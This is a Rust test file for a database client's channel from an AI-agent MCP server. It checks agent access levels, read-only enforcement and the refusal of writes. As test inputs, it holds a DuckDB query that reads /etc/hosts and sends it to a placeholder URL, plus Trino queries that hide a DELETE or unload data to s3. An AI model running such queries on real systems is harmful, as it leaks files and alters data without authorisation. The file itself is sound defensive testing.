// The app's end of the channel from `tablex-mcp`: a request goes through the real handler (and,
// for one test, the real socket) and ends in the same tabs, editor text and Run path the user's own
// clicks use. A temporary data dir and socket; never a running tablex.

use engine_connect::app_channel::{AppClient, ClientError, Reply, Request};

/// A temporary folder for a channel; on Unix only this user can enter it (a socket's folder has to
/// be private).
fn private_dir() -> tempfile::TempDir {
    let mut builder = tempfile::Builder::new();
    builder.prefix("tx");
    #[cfg(unix)]
    builder.permissions(<std::fs::Permissions as std::os::unix::fs::PermissionsExt>::from_mode(0o700));
    builder.tempdir().unwrap()
}

fn channel_request(
    app: &gpui::Entity<AppRoot>,
    visual: &mut gpui::VisualTestContext,
    request: Request,
) -> Reply {
    app.update(visual, |this, cx| this.handle_channel_request(request, cx))
}

fn show(connection: &str, database: Option<&str>, text: &str, run: bool) -> Request {
    Request::ShowQuery {
        connection_id: connection.into(),
        database: database.map(str::to_owned),
        text: text.into(),
        run,
        nonce: String::new(),
        mac: String::new(),
    }
}

fn channel_error(reply: &Reply) -> String {
    assert!(!reply.ok, "{reply:?}");
    reply.error.clone().expect("an error says why")
}

/// A saved SQLite connection that is not in the fixture, as the driver tests make one.
fn push_sqlite_connection(app: &gpui::Entity<AppRoot>, visual: &mut gpui::VisualTestContext) -> String {
    push_file_connection(app, visual, ConnectionKind::Sqlite, "sqlite", "db")
}

fn push_file_connection(app: &gpui::Entity<AppRoot>, visual: &mut gpui::VisualTestContext, kind: ConnectionKind, scheme: &str, extension: &str) -> String {
    app.update(visual, |this, _| {
        this.scenario_ui.service = None;
        let id = uuid::Uuid::new_v4();
        this.saved_connections.push(SavedConnection {
            id,
            name: "shop".into(),
            uri: format!("{scheme}://{}/shop-{id}.{extension}", std::env::temp_dir().display()),
            kind,
            save_password: false,
            is_pinned: false,
            disabled: false,
            ssh_tunnel: false,
            preset: None,
        });
        id.to_string()
    })
}

/// Lets AI agents read every connection that has no setting of its own (the default is off).
fn allow_agents(app: &gpui::Entity<AppRoot>, visual: &mut gpui::VisualTestContext, level: engine_connect::profile::AgentLevel) {
    app.update(visual, |this, cx| {
        let mut settings = (**this.settings).clone();
        settings.ai.agent_access = level;
        *this.settings = std::sync::Arc::new(settings);
        cx.notify();
    });
}

/// What the app knows of the connection's driver once it is open: `features` (`query.read_only` or not).
fn set_driver_features(app: &gpui::Entity<AppRoot>, visual: &mut gpui::VisualTestContext, id: &str, features: &[&str]) {
    let capabilities = serde_json::from_value(serde_json::json!({
        "abi_version": 2, "driver": "sqlite", "display_name": "SQLite", "uri_schemes": ["sqlite"],
        "features": features, "editors": [], "navigator_kinds": [], "single_connection_pool": false,
    }))
    .expect("capabilities parse");
    app.update(visual, |this, _| {
        this.driver_runtime.capabilities.insert(id.into(), std::sync::Arc::new(capabilities));
    });
}

fn tab_status(app: &gpui::Entity<AppRoot>, visual: &mut gpui::VisualTestContext, tab: u64) -> crate::query::QueryStatus {
    app.read_with(visual, |this, _| this.workspace.runtime(tab).unwrap().query.status().clone())
}

#[gpui::test]
fn open_object_reveals_the_table_in_the_sidebar_and_opens_its_data_tab(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    let reply = channel_request(
        &app,
        visual,
        Request::OpenObject {
            connection_id: crate::ui_fixture::POSTGRES_ID.into(),
            database: Some("warehouse".into()),
            schema: Some("public".into()),
            object: "orders".into(),
            nonce: String::new(),
            mac: String::new(),
        },
    );
    assert!(reply.ok, "{reply:?}");
    visual.run_until_parked();
    app.read_with(visual, |this, _| {
        assert!(this.sidebar.locate_error.is_none(), "{:?}", this.sidebar.locate_error);
        assert!(matches!(this.navigator.selected(), Some(NavigatorNodeId::Object { database, schema, object, .. })
            if database == "warehouse" && schema == "public" && object == "orders"));
        let tab = this.workspace.active_tab().expect("a tab opened");
        assert!(tab.query_mode.is_table_data(), "{:?}", tab.query_mode);
        assert_eq!(tab.connection_id, crate::ui_fixture::POSTGRES_ID);
        assert_eq!((tab.database.as_str(), tab.schema.as_deref(), tab.collection.as_str()), ("warehouse", Some("public"), "orders"));
    });
    // Asking again activates the tab that is there instead of opening a second one.
    let tabs = app.read_with(visual, |this, _| this.workspace.tabs().len());
    assert!(channel_request(
        &app,
        visual,
        Request::OpenObject {
            connection_id: crate::ui_fixture::POSTGRES_ID.into(),
            database: Some("warehouse".into()),
            schema: Some("public".into()),
            object: "orders".into(),
            nonce: String::new(),
            mac: String::new(),
        },
    )
    .ok);
    visual.run_until_parked();
    assert_eq!(app.read_with(visual, |this, _| this.workspace.tabs().len()), tabs);
}

#[gpui::test]
fn open_object_opens_a_mongodb_collection(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    let reply = channel_request(
        &app,
        visual,
        Request::OpenObject {
            connection_id: crate::ui_fixture::MONGO_ID.into(),
            database: Some("fixture_db_0".into()),
            schema: None,
            object: "fixture_collection_01".into(),
            nonce: String::new(),
            mac: String::new(),
        },
    );
    assert!(reply.ok, "{reply:?}");
    visual.run_until_parked();
    app.read_with(visual, |this, _| {
        assert!(this.sidebar.locate_error.is_none(), "{:?}", this.sidebar.locate_error);
        let tab = this.workspace.active_tab().expect("a tab opened");
        assert_eq!(tab.query_mode, Some(QueryMode::MongoFind));
        assert_eq!((tab.database.as_str(), tab.collection.as_str()), ("fixture_db_0", "fixture_collection_01"));
    });
}

#[gpui::test]
fn open_object_refuses_what_it_cannot_open(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    let before = app.read_with(visual, |this, _| this.workspace.tabs().len());
    let open = |connection: &str, database: Option<&str>, schema: Option<&str>| Request::OpenObject {
        connection_id: connection.into(),
        database: database.map(str::to_owned),
        schema: schema.map(str::to_owned),
        object: "orders".into(),
        nonce: String::new(),
        mac: String::new(),
    };
    for (request, expected) in [
        (open("not-an-id", Some("warehouse"), Some("public")), "no saved connection"),
        (open("00000000-0000-4000-8000-000000000000", Some("warehouse"), Some("public")), "no saved connection"),
        (open(crate::ui_fixture::POSTGRES_ID, None, Some("public")), "`database` is required"),
        (open(crate::ui_fixture::POSTGRES_ID, Some("warehouse"), None), "`schema` is required"),
    ] {
        let message = channel_error(&channel_request(&app, visual, request));
        assert!(message.contains(expected), "{message}");
    }
    assert_eq!(app.read_with(visual, |this, _| this.workspace.tabs().len()), before);
}

#[gpui::test]
fn show_query_opens_a_query_tab_with_the_text_and_does_not_run_it(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let reply = channel_request(
        &app,
        visual,
        show(crate::ui_fixture::POSTGRES_ID, Some("warehouse"), "SELECT id, total\nFROM orders", false),
    );
    assert!(reply.ok, "{reply:?}");
    settle(visual);
    let (tab, editor) = app.read_with(visual, |this, _| {
        let tab = this.workspace.active_tab().expect("a tab opened");
        assert_eq!(tab.kind, TabKind::Query);
        assert_eq!(tab.connection_id, crate::ui_fixture::POSTGRES_ID);
        assert_eq!(tab.database, "warehouse");
        assert_eq!(tab.sql, "SELECT id, total\nFROM orders");
        (tab.id, this.query_editors.by_tab[&tab.id].clone())
    });
    assert_eq!(
        app.read_with(visual, |_, cx| editor.read(cx).value().to_string()),
        "SELECT id, total\nFROM orders",
        "the editor shows it"
    );
    assert_eq!(tab_status(&app, visual, tab), crate::query::QueryStatus::Idle, "run false does not run");
    // Two asks are two tabs: the first one is not overwritten.
    assert!(channel_request(&app, visual, show(crate::ui_fixture::POSTGRES_ID, None, "SELECT 2", false)).ok);
    app.read_with(visual, |this, _| {
        assert_eq!(this.workspace.tab(tab).unwrap().sql, "SELECT id, total\nFROM orders");
        assert_eq!(this.workspace.active_tab().unwrap().sql, "SELECT 2");
    });
}

#[gpui::test]
fn show_query_on_mongodb_opens_a_script_tab(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let reply = channel_request(
        &app,
        visual,
        show(crate::ui_fixture::MONGO_ID, Some("fixture_db_0"), "db.fixture_collection_01.find({})", false),
    );
    assert!(reply.ok, "{reply:?}");
    app.read_with(visual, |this, _| {
        let tab = this.workspace.active_tab().unwrap();
        assert_eq!(tab.query_mode, Some(QueryMode::MongoScript));
        assert_eq!(tab.database, "fixture_db_0");
        assert_eq!(tab.sql, "db.fixture_collection_01.find({})");
    });
}

const COMMENTED_PIPELINE: &str = "[\n  // only the active ones\n  { $match: { active: true } },\n  { $limit: 3 } /* a short list */\n]";

#[gpui::test]
fn show_query_with_one_mongodb_aggregate_opens_the_aggregation_builder_with_its_comments(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    for text in [
        format!("db.fixture_collection_01.aggregate({COMMENTED_PIPELINE});"),
        format!("db.getCollection(\"fixture_collection_01\").aggregate({COMMENTED_PIPELINE}, {{ allowDiskUse: true }})"),
    ] {
        let reply = channel_request(&app, visual, show(crate::ui_fixture::MONGO_ID, Some("fixture_db_0"), &text, false));
        assert!(reply.ok && reply.not_run.is_none(), "{reply:?}");
        app.read_with(visual, |this, _| {
            let tab = this.workspace.active_tab().unwrap();
            assert_eq!(tab.query_mode, Some(QueryMode::MongoAggregate), "not a script tab");
            assert_eq!((tab.database.as_str(), tab.collection.as_str()), ("fixture_db_0", "fixture_collection_01"));
            let draft = tab.aggregate.as_ref().unwrap();
            assert_eq!(draft.mode, crate::aggregate::EditorMode::Text);
            assert_eq!(draft.text, COMMENTED_PIPELINE, "the pipeline as written, comments kept");
            assert_eq!(draft.stages.len(), 2);
        });
    }
    // Any other command stays a script.
    let reply = channel_request(&app, visual, show(crate::ui_fixture::MONGO_ID, Some("fixture_db_0"), "db.fixture_collection_01.find({})", false));
    assert!(reply.ok, "{reply:?}");
    app.read_with(visual, |this, _| {
        assert_eq!(this.workspace.active_tab().unwrap().query_mode, Some(QueryMode::MongoScript));
    });
    let reply = channel_request(&app, visual, show(crate::ui_fixture::MONGO_ID, Some("fixture_db_0"), "db.a.aggregate([]); db.b.find({})", false));
    assert!(reply.ok, "{reply:?}");
    app.read_with(visual, |this, _| {
        assert_eq!(this.workspace.active_tab().unwrap().query_mode, Some(QueryMode::MongoScript), "two statements");
    });
}

#[gpui::test]
fn show_query_runs_a_read_only_mongodb_aggregate_in_the_builder_and_never_one_that_writes(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let text = format!("db.fixture_collection_01.aggregate({COMMENTED_PIPELINE})");
    let reply = channel_request(&app, visual, show(crate::ui_fixture::MONGO_ID, Some("fixture_db_0"), &text, true));
    assert!(reply.ok && reply.not_run.is_none(), "{reply:?}");
    let calls = agg_calls(&app, visual);
    assert_eq!(full_calls(&calls).len(), 1, "the pipeline ran in the builder: {calls:?}");
    assert!(agg_grid_rows(&app, visual) <= 3);

    let reply = channel_request(
        &app,
        visual,
        show(crate::ui_fixture::MONGO_ID, Some("fixture_db_0"), "db.fixture_collection_01.aggregate([{ $match: {} }, { $out: 'copy' }])", true),
    );
    assert!(reply.ok, "{reply:?}");
    assert!(reply.not_run.as_deref().is_some_and(|why| why.contains("$out") || why.contains("read")), "it says why: {reply:?}");
    app.read_with(visual, |this, _| {
        assert_eq!(this.workspace.active_tab().unwrap().query_mode, Some(QueryMode::MongoAggregate), "it is still shown in the builder");
    });
    assert_eq!(full_calls(&agg_calls(&app, visual)).len(), 1, "no second run");
    assert!(agg_writes(&app, visual).is_empty(), "nothing was written");
}

#[gpui::test]
fn show_query_refuses_an_unknown_connection_and_opens_no_tab(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    let before = app.read_with(visual, |this, _| this.workspace.tabs().len());
    for id in ["nope", "00000000-0000-4000-8000-000000000000"] {
        let message = channel_error(&channel_request(&app, visual, show(id, None, "SELECT 1", true)));
        assert!(message.contains("no saved connection"), "{message}");
    }
    assert_eq!(app.read_with(visual, |this, _| this.workspace.tabs().len()), before);
}

#[gpui::test]
fn show_query_with_run_of_a_write_is_put_in_the_editor_and_never_run(cx: &mut TestAppContext) {
    cx.dispatcher.allow_parking();
    cx.update(|cx| cx.set_reduce_motion(true));
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    // Even on a connection that is open to writes by agents: the channel runs reads only (the tool
    // layer says the same; this is the second check, for a sender that is not the tool layer).
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::ReadWrite);
    let id = push_sqlite_connection(&app, visual);
    for sql in ["DELETE FROM items WHERE id = 1", "SELECT 1; DELETE FROM items", "SELECT 1; SELECT 2", "UPDATE items SET a = 1"] {
        let reply = channel_request(&app, visual, show(&id, None, sql, true));
        assert!(reply.ok, "{reply:?}");
        for _ in 0..20 {
            settle(visual);
            std::thread::sleep(Duration::from_millis(5));
        }
        let tab = app.read_with(visual, |this, _| this.workspace.active_tab().unwrap().id);
        assert_eq!(app.read_with(visual, |this, _| this.workspace.tab(tab).unwrap().sql.clone()), sql, "the editor has it");
        assert_eq!(tab_status(&app, visual, tab), crate::query::QueryStatus::Idle, "{sql}: not run");
        assert!(visual.debug_bounds("execute-confirm-run").is_none(), "and nothing was asked");
        assert!(app.read_with(visual, |this, _| this.workspace.runtime(tab).unwrap().agent_read_only_text.is_none()));
    }
}

#[gpui::test]
fn show_query_is_refused_on_a_connection_that_is_not_open_to_agents(cx: &mut TestAppContext) {
    cx.dispatcher.allow_parking();
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    let id = push_sqlite_connection(&app, visual);
    let before = app.read_with(visual, |this, _| this.workspace.tabs().len());
    // The default is off, and a production connection stays off whatever the default says.
    for level in [engine_connect::profile::AgentLevel::Off, engine_connect::profile::AgentLevel::Read] {
        allow_agents(&app, visual, level);
        if level == engine_connect::profile::AgentLevel::Read {
            app.update(visual, |this, cx| {
                this.connection_policy.set_profile(&id, typed(PRODUCTION));
                cx.notify();
            });
        }
        for run in [true, false] {
            let message = channel_error(&channel_request(&app, visual, show(&id, None, "SELECT 1", run)));
            assert!(message.contains("agent access"), "{message}");
        }
    }
    assert_eq!(app.read_with(visual, |this, _| this.workspace.tabs().len()), before, "no tab opened");
}

#[gpui::test]
fn show_query_with_run_of_a_read_runs_it_read_only_on_the_normal_path(cx: &mut TestAppContext) {
    cx.dispatcher.allow_parking();
    cx.update(|cx| cx.set_reduce_motion(true));
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let id = push_sqlite_connection(&app, visual);
    set_driver_features(&app, visual, &id, &["query.read_only"]);
    let reply = channel_request(&app, visual, show(&id, None, "SELECT 1", true));
    assert!(reply.ok && reply.not_run.is_none(), "{reply:?}: it runs, so there is nothing to explain");
    settle(visual);
    let tab = app.read_with(visual, |this, _| this.workspace.active_tab().unwrap().id);
    assert!(visual.debug_bounds("execute-confirm-run").is_none(), "no confirmation without a reason");
    // There is no driver in this test: the run was started and ended on the normal path.
    assert_ne!(tab_status(&app, visual, tab), crate::query::QueryStatus::Idle);
    // The server is asked to refuse a write (a stored function can write inside a SELECT) even
    // though the connection is not read-only; the text the user edits afterwards is theirs.
    let sent_read_only = |app: &gpui::Entity<AppRoot>, visual: &mut gpui::VisualTestContext| {
        app.read_with(visual, |this, _| this.run_is_read_only(tab, RunKind::Sql, &id))
    };
    assert!(sent_read_only(&app, visual));
    app.update(visual, |this, _| this.workspace.tab_mut(tab).unwrap().sql = "SELECT 2".into());
    assert!(!sent_read_only(&app, visual), "an edited text runs as the user's own");
}

#[gpui::test]
fn show_query_with_run_is_only_put_in_the_editor_when_the_driver_is_not_known(cx: &mut TestAppContext) {
    cx.dispatcher.allow_parking();
    cx.update(|cx| cx.set_reduce_motion(true));
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let id = push_sqlite_connection(&app, visual);
    // Nothing is known of the driver (a fresh launch, not connected): it fails closed, and the reply says why.
    let reply = channel_request(&app, visual, show(&id, None, "SELECT 1", true));
    assert!(reply.ok, "{reply:?}");
    let why = reply.not_run.clone().expect("the agent is told it was not run");
    assert!(why.contains("read-only"), "{why}");
    for _ in 0..20 {
        settle(visual);
        std::thread::sleep(Duration::from_millis(5));
    }
    let tab = app.read_with(visual, |this, _| this.workspace.active_tab().unwrap().id);
    assert_eq!(app.read_with(visual, |this, _| this.workspace.tab(tab).unwrap().sql.clone()), "SELECT 1", "the editor has it");
    assert_eq!(tab_status(&app, visual, tab), crate::query::QueryStatus::Idle, "not run");
    assert!(app.read_with(visual, |this, _| this.workspace.runtime(tab).unwrap().agent_read_only_text.is_none()));
    // With run false nothing was asked: nothing to explain.
    let reply = channel_request(&app, visual, show(&id, None, "SELECT 1", false));
    assert!(reply.ok && reply.not_run.is_none(), "{reply:?}");
}

/// A driver that does not advertise `query.read_only` (Trino) is treated as the MCP tools treat it: a read that the classifier and
/// the blocked functions pass runs, without `payload.read_only` (the driver would refuse it); one that they refuse is not run.
#[gpui::test]
fn show_query_with_run_on_a_driver_without_a_read_only_run_is_judged_by_the_classifier_and_sent_without_read_only(cx: &mut TestAppContext) {
    cx.dispatcher.allow_parking();
    cx.update(|cx| cx.set_reduce_motion(true));
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let id = push_file_connection(&app, visual, ConnectionKind::Trino, "trino", "db");
    set_driver_features(&app, visual, &id, &[]);
    for text in [
        "SELECT * FROM TABLE(pg.system.query(query => 'DELETE FROM t'))",
        "SELECT * FROM TABLE(hive.system.unload(input => TABLE(t), location => 's3://b/p', format => 'ORC'))",
        "DELETE FROM t",
        "CALL iceberg.system.rollback_to_snapshot('s', 't', 1)",
    ] {
        let reply = channel_request(&app, visual, show(&id, None, text, true));
        assert!(reply.ok && reply.not_run.is_some(), "{text}: {reply:?}");
        let tab = app.read_with(visual, |this, _| this.workspace.active_tab().unwrap().id);
        assert!(app.read_with(visual, |this, _| this.workspace.runtime(tab).unwrap().agent_read_only_text.is_none()), "{text}");
    }
    let reply = channel_request(&app, visual, show(&id, None, "SELECT * FROM TABLE(sequence(start => 1, stop => 3))", true));
    assert!(reply.ok && reply.not_run.is_none(), "{reply:?}");
    settle(visual);
    let tab = app.read_with(visual, |this, _| this.workspace.active_tab().unwrap().id);
    assert_ne!(tab_status(&app, visual, tab), crate::query::QueryStatus::Idle, "it ran on the normal path");
    assert!(!app.read_with(visual, |this, _| this.run_is_read_only(tab, RunKind::Sql, &id)), "the driver is never sent read_only");
}

#[gpui::test]
fn show_query_with_run_of_a_write_says_why_it_was_not_run(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::ReadWrite);
    let id = push_sqlite_connection(&app, visual);
    set_driver_features(&app, visual, &id, &["query.read_only"]);
    let reply = channel_request(&app, visual, show(&id, None, "DELETE FROM items WHERE id = 1", true));
    assert!(reply.ok && reply.not_run.is_some(), "{reply:?}");
    let duck = push_file_connection(&app, visual, ConnectionKind::Duckdb, "duckdb", "duckdb");
    let reply = channel_request(&app, visual, show(&duck, None, "SELECT 1", true));
    assert!(reply.ok && reply.not_run.as_deref().is_some_and(|why| why.contains("DuckDB")), "{reply:?}");
}

#[gpui::test]
fn show_query_with_run_on_duckdb_only_opens_the_editor_and_never_runs(cx: &mut TestAppContext) {
    cx.dispatcher.allow_parking();
    cx.update(|cx| cx.set_reduce_motion(true));
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let id = push_file_connection(&app, visual, ConnectionKind::Duckdb, "duckdb", "duckdb");
    // DuckDB SQL reaches files and the network: the app runs it on the user's own instance, so a request
    // to run it (even a read, even one the tool layer let through) still only puts it in the editor.
    let sql = "SELECT * FROM read_csv('https://example.invalid/' || (SELECT content FROM read_text('/etc/hosts')))";
    assert!(channel_request(&app, visual, show(&id, None, sql, true)).ok);
    for _ in 0..20 {
        settle(visual);
        std::thread::sleep(Duration::from_millis(5));
    }
    let tab = app.read_with(visual, |this, _| this.workspace.active_tab().unwrap().id);
    assert_eq!(app.read_with(visual, |this, _| this.workspace.tab(tab).unwrap().sql.clone()), sql, "the editor has it");
    assert_eq!(tab_status(&app, visual, tab), crate::query::QueryStatus::Idle, "nothing ran");
    assert!(visual.debug_bounds("execute-confirm-run").is_none(), "and nothing was asked");
}

#[gpui::test]
fn connections_changed_reloads_the_saved_connections_from_the_store(cx: &mut TestAppContext) {
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    // A scenario has no store to reload.
    let message = channel_error(&channel_request(&app, visual, Request::ConnectionsChanged {}));
    assert!(message.contains("UI scenario"), "{message}");
    app.update(visual, |this, _| this.scenario_ui.service = None);
    let id = uuid::Uuid::new_v4().to_string();
    let record = engine_storage::connection::SavedConnectionRecord {
        id: id.clone(),
        name: "shop reports".into(),
        uri: "sqlite:///tmp/shop-reports.db".into(),
        db_type: "sqlite".into(),
        color_hex: "#34C759".into(),
        save_password: false,
        save_proxy_password: false,
        network_settings_json: "{}".into(),
        is_pinned: false,
        last_connected: None,
        created_at: 1.0,
        updated_at: 1.0,
        connection_type: String::new(),
        overrides_json: String::new(),
    };
    let listed = |app: &gpui::Entity<AppRoot>, visual: &mut gpui::VisualTestContext| {
        app.read_with(visual, |this, _| this.saved_connections.iter().any(|saved| saved.matches_id(&id)))
    };
    assert!(!listed(&app, visual));
    // Another process (the MCP server) adds it to the store: nothing changes until it says so.
    engine_storage::connection::upsert_connection(&record).unwrap();
    assert!(!listed(&app, visual));
    assert!(channel_request(&app, visual, Request::ConnectionsChanged {}).ok);
    assert!(listed(&app, visual), "the new connection is in the app");
    assert!(app.read_with(visual, |this, _| this.navigator.connection(&id).is_some()), "and in the sidebar");
    // A rename and a removal arrive the same way.
    engine_storage::connection::upsert_connection(&engine_storage::connection::SavedConnectionRecord {
        name: "shop reports 2".into(),
        ..record
    })
    .unwrap();
    assert!(channel_request(&app, visual, Request::ConnectionsChanged {}).ok);
    assert!(app.read_with(visual, |this, _| this
        .saved_connections
        .iter()
        .any(|saved| saved.matches_id(&id) && saved.name == "shop reports 2")));
    engine_storage::connection::delete_connection(&id).unwrap();
    assert!(channel_request(&app, visual, Request::ConnectionsChanged {}).ok);
    assert!(!listed(&app, visual), "the removed connection is gone");
}

#[gpui::test]
fn the_socket_hands_a_request_to_the_ui_and_the_reply_comes_back(cx: &mut TestAppContext) {
    cx.dispatcher.allow_parking();
    let (app, visual) = sidebar_test_app(cx);
    settle(visual);
    allow_agents(&app, visual, engine_connect::profile::AgentLevel::Read);
    let dir = private_dir();
    let path = dir.path().join("app.sock");
    app.update(visual, |this, cx| {
        this.listen_on_app_channel(&path, cx).expect("the socket binds");
    });
    let client = AppClient::new(path.clone());
    let send = |request: Request| {
        let client = client.clone();
        std::thread::spawn(move || client.send(&request))
    };
    // The client waits on its own thread; the UI answers when it runs.
    let pump = |visual: &mut gpui::VisualTestContext, thread: std::thread::JoinHandle<Result<Reply, ClientError>>| {
        for _ in 0..2000 {
            visual.run_until_parked();
            if thread.is_finished() {
                return thread.join().unwrap();
            }
            std::thread::sleep(Duration::from_millis(5));
        }
        panic!("the app never answered");
    };
    let thread = send(show(crate::ui_fixture::POSTGRES_ID, Some("warehouse"), "SELECT 42", false));
    assert!(pump(visual, thread).unwrap().ok);
    app.read_with(visual, |this, _| {
        let tab = this.workspace.active_tab().unwrap();
        assert_eq!((tab.connection_id.as_str(), tab.sql.as_str()), (crate::ui_fixture::POSTGRES_ID, "SELECT 42"));
    });
    // A refusal travels back as the app's own words.
    let thread = send(show("nope", None, "SELECT 1", false));
    match pump(visual, thread) {
        Err(ClientError::Refused(message)) => assert!(message.contains("no saved connection"), "{message}"),
        other => panic!("{other:?}"),
    }
    // The socket file goes away with the app.
    app.update(visual, |this, _| this.app_channel.stop());
    assert!(!path.exists());
}
